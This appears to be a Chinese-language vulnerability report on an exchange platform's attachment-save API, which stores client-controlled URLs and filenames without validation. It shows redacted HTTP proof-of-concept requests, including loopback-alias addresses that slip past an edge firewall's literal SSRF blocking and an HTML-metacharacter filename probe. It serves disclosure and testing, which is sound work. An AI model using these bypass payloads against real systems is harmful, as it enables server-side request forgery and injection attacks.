# 企业认证附件保存接口：客户端可控 URL / filename 无服务端校验

## 结论形态
- 端点：POST `/fe-ex-api/saveCompanyCertificationAttachment`（JSON）
- 回读：POST `/fe-ex-api/getCompanyCertificationAttachment`（body `{}`）
- 认证：`exchange-token: <自有会话>`，`exchange-client: pc`
- 行为：客户端提交的 `{\"<槽位>\":\"<url>\", \"<槽位>_filename\":\"<name>\"}` 直接落库，读接口原样回显。
- 缺失的校验（逐项实测）：归属校验（可用不存在的对象键）、对象存在性校验、域白名单（example.com 通过）、字符过滤（尖括号通过）。

## 原始报文（脱敏）
### 1) 阳性对照：正常上传
```
POST /fe-ex-api/common/uploadCompanyCertificationFile HTTP/1.1
Host: <TARGET>
exchange-token: <REDACTED>
exchange-client: pc
Content-Type: multipart/form-data; boundary=----X

-- ----X
Content-Disposition: form-data; name="file"; filename="probe.png"
Content-Type: image/png

<1KB PNG bytes>
-- ----X--
```
```
HTTP 200 {"code":"0","msg":"Success","data":{"filename":"probe_<marker>.png","url":"https://<bucket>/<path>.png"}}
```

### 2) 写同桶中不存在的对象键
```
POST /fe-ex-api/saveCompanyCertificationAttachment HTTP/1.1
Host: <TARGET>
exchange-token: <REDACTED>
Content-Type: application/json

{"2":"https://<bucket>/<uid>/common/image/<RANDOM-NOT-EXIST>.png","2_filename":"probe.png"}
```
```
HTTP 200 {"code":"0","msg":"Success","message":null,"data":null}
```

### 3) 回读原样回显
```
POST /fe-ex-api/getCompanyCertificationAttachment HTTP/1.1
Host: <TARGET>
exchange-token: <REDACTED>
Content-Type: application/json

{}
```
```
HTTP 200 {"code":"0","data":{"companyCertificationAttachment":{
  "2":"https://<bucket>/<uid>/common/image/<RANDOM-NOT-EXIST>.png",
  "2_filename":"probe.png", ...}}}
```

### 4) 内网回环同义地址（应用层通过，边缘未拦）
```
{"8":"http://[::1]:1/probe.png","8_filename":"v8_ipv6loop"}
```
```
HTTP 200 {"code":"0","msg":"Success"}
回读："8":"http://[::1]:1/probe.png"
```
同批通过：`http://127.1:1/...`、`http://0.0.0.0:1/...`

### 5) 外部域 + 含 HTML 元字符的文件名
```
{"7":"https://example.com/probe7.png","7_filename":"<PROBE-NOFILE>"}
```
```
HTTP 200 {"code":"0"}
回读："7":"https://example.com/probe7.png"、"7_filename":"<PROBE-NOFILE>"
```

### 6) 阴性对照：边缘 ALB 字面规则
```
{"14":"http://127.0.0.1:1/probe.png"}
```
```
HTTP 403
Server: awselb/2.0
<html><title>403 Forbidden</title>...
```
同样被边缘拦的字面量：`localhost`、十进制 IP（如 2130706433）、百分号编码形式、`169.254.169.254`。
这属于边缘字符串匹配，不是应用层校验——所以 `[::1]` / `127.1` / `0.0.0.0` 能过。

## 判据
1. 写请求 `code=0`；
2. 回读接口出现**逐字节相同**的原值；
3. 若被 403 且 `Server: awselb/2.0`，先归因到边缘，换同义地址复测；
4. 若回读值被平台重写成自己的签名 URL，则不算未校验。

## 未验证 / 下一步
- 审核端是否在审核时二次拉取该 URL（→ 服务端请求校验缺失 / SSRF）。
- 审核端是否不转义渲染 `filename`（→ 存储型输出编码问题）。
- 未做跨用户读取、未枚举他人对象、未上传脚本内容。
- 记录处于 stats=1/status=5（已提交待审）时附件仍可任意替换，说明提交后没有冻结编辑。